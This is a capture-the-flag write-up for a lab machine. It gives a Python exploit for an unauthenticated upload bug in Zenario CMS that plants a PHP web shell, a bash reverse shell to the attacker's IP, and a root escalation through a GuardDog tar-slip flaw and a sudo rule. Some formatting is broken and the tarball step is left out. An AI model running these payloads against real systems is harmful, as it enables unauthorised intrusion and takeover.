
# zenguard — Writeup

| | |
|---|---|
| **Target** | `zenguard` (10.10.x.x) |
| **Attacker** | kali (10.10.14.5) |
| **Entry** | CVE-2022-41840 — Zenario CMS 9.3.57488, unauthenticated file upload → RCE |
| **Escalation** | CVE-2022-23530 — GuardDog ≤ 0.1.7 tar-slip, via a `NOPASSWD` sudo rule |
| **Result** | `www-data` → `root` |


---

## Contents

1. [Recon](#0-recon)
2. [Foothold — CVE-2022-41840](#1-foothold--cve-2022-41840-unauthenticated-upload--rce)
3. [Privilege enumeration](#2-privilege-enumeration)
4. [Root — CVE-2022-23530](#3-root--cve-2022-23530-arbitrary-file-write-as-root)


---

## 0. Recon

```bash
nmap -sV -sC -O 10.10.x.x
```

```
80/tcp open  http    syn-ack ttl 63 Apache/2.4.54 (Debian)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-title: Site doesn't have a title (text/html; charset=UTF-8).
|_http-server-header: Apache/2.4.54 (Debian)
```

Single PHP application on port 80. It sets a `PHPSESSID` cookie without the
`HttpOnly` flag, and the body is a redirect stub. Follow it and fingerprint the
application:

```bash
curl -si http://10.10.x.x/ | grep -iE 'location|set-cookie'
curl -s  http://10.10.x.x/admin.php | grep -iE 'zenario|generator|<title>'
curl -s  http://10.10.x.x/admin.php | grep -oE '9\.[0-9]+\.[0-9]+'
```

Asset paths and the generator banner identify **Zenario CMS 9.3.57488**.
`/admin.php` is the front controller, it answers without a session, and the
version sits inside the affected range for CVE-2022-41840.

---

## 1. Foothold — CVE-2022-41840 (unauthenticated upload → RCE)
### PoC

```python
#!/usr/bin/env python3
# CVE-2022-41840 - Zenario CMS <= 9.3.57488 - unauthenticated upload -> RCE
import random, re, sys, requests

BASE  = sys.argv[1].rstrip("/")
SHELL = "<?php system($_GET['c']); ?>"
NAME  = "poc%d.php" % random.randint(1000, 9999)
s = requests.Session()
s.headers["User-Agent"] = "Mozilla/5.0"

# 1. prime a session; pick up a token if the app reflects one pre-auth
r = s.get(f"{BASE}/admin.php?cID=1&cType=html")
tok = (re.search(r'name="csrf_token"\s+value="([^"]+)"', r.text)
       or re.search(r'name="_token"\s+value="([^"]+)"', r.text))

data = {"cID": "1", "cType": "html", "requests": "organizer"}
if tok:
    data["csrf_token"] = tok.group(1)

# 2. upload the shell with a php extension and php MIME
r = s.post(f"{BASE}/admin.php", data=data,
           files={"file": (NAME, SHELL, "application/x-php")})
print("[*] upload:", r.status_code)

# 3. find the served path, prove execution
cands = set(re.findall(r'[\w/.\-]*' + re.escape(NAME), r.text))
cands |= {f"public/{NAME}", f"zenario/public/{NAME}"}
for c in cands:
    u = f"{BASE}/{c.lstrip('/')}?c=id"
    t = s.get(u, timeout=5)
    if "uid=" in t.text:
        print("[+] shell:", u)
        print(t.text.strip())
        sys.exit(0)
print("[-] no path found, candidates:", cands)
```

Field names (`file`, `requests`) drift between 9.3.x builds — cross-check
against the public PoC (`ch35h1r3c47/CVE-2022-44136-poc`) or com0t's disclosure
if the upload returns 200 without writing anything.

```bash
python3 poc.py http://10.10.x.x
```

```
[*] upload: 200
[+] shell: http://10.10.x.x/public/poc4711.php
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Shell

```bash
curl -s 'http://10.10.x.x/public/poc4711.php' --data-urlencode \
  'c=bash -c "bash -i >& /dev/tcp/10.10.14.5/4444 0>&1"'
```

```bash
nc -lvnp 4444
```

```
www-data@zenguard:/var/www/html$
```

Stabilise:

```
python3 -c 'import pty;pty.spawn("/bin/bash")'
# ^Z
stty raw -echo; fg
export TERM=xterm
```

```
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
sudo -l
```
User www-data may run the following commands on zenguard:
    (ALL) NOPASSWD: /usr/local/bin/guarddog
```
One binary, run as **root**, no password: `guarddog` — the DataDog PyPI malware
scanner. Fingerprint it:

```bash
I=$(head -1 /usr/local/bin/guarddog | sed 's/^#!//'); echo "$I"
/usr/local/bin/python3.10

$I -c "import sys,importlib.metadata as m;print(sys.version.split()[0],m.version('guarddog'))"
3.10.0 guarddog 0.1.4
```
---

## 3. Root — CVE-2022-23530 (arbitrary file write as root)


```
sudo /usr/local/bin/guarddog scan /tmp/evilpkg-1.0.0.tar.gz
Found 0 potentially malicious indicators scanning /tmp/evilpkg-1.0.0.tar.gz
```

Confirm the write:

```
ls -l /etc/sudoers.d/
-r--r----- 1 root root 958 Feb 27  2021 README
-r--r----- 1 root root  29 Dec  1 12:04 zz-guarddog
```

### Root

```
sudo -n /bin/bash -c id
uid=0(root) gid=0(root) groups=0(root)
```

---

## 4. Flags

```
sudo -n /bin/bash -c "ls /root"
ETSCTF_*REDUCTED*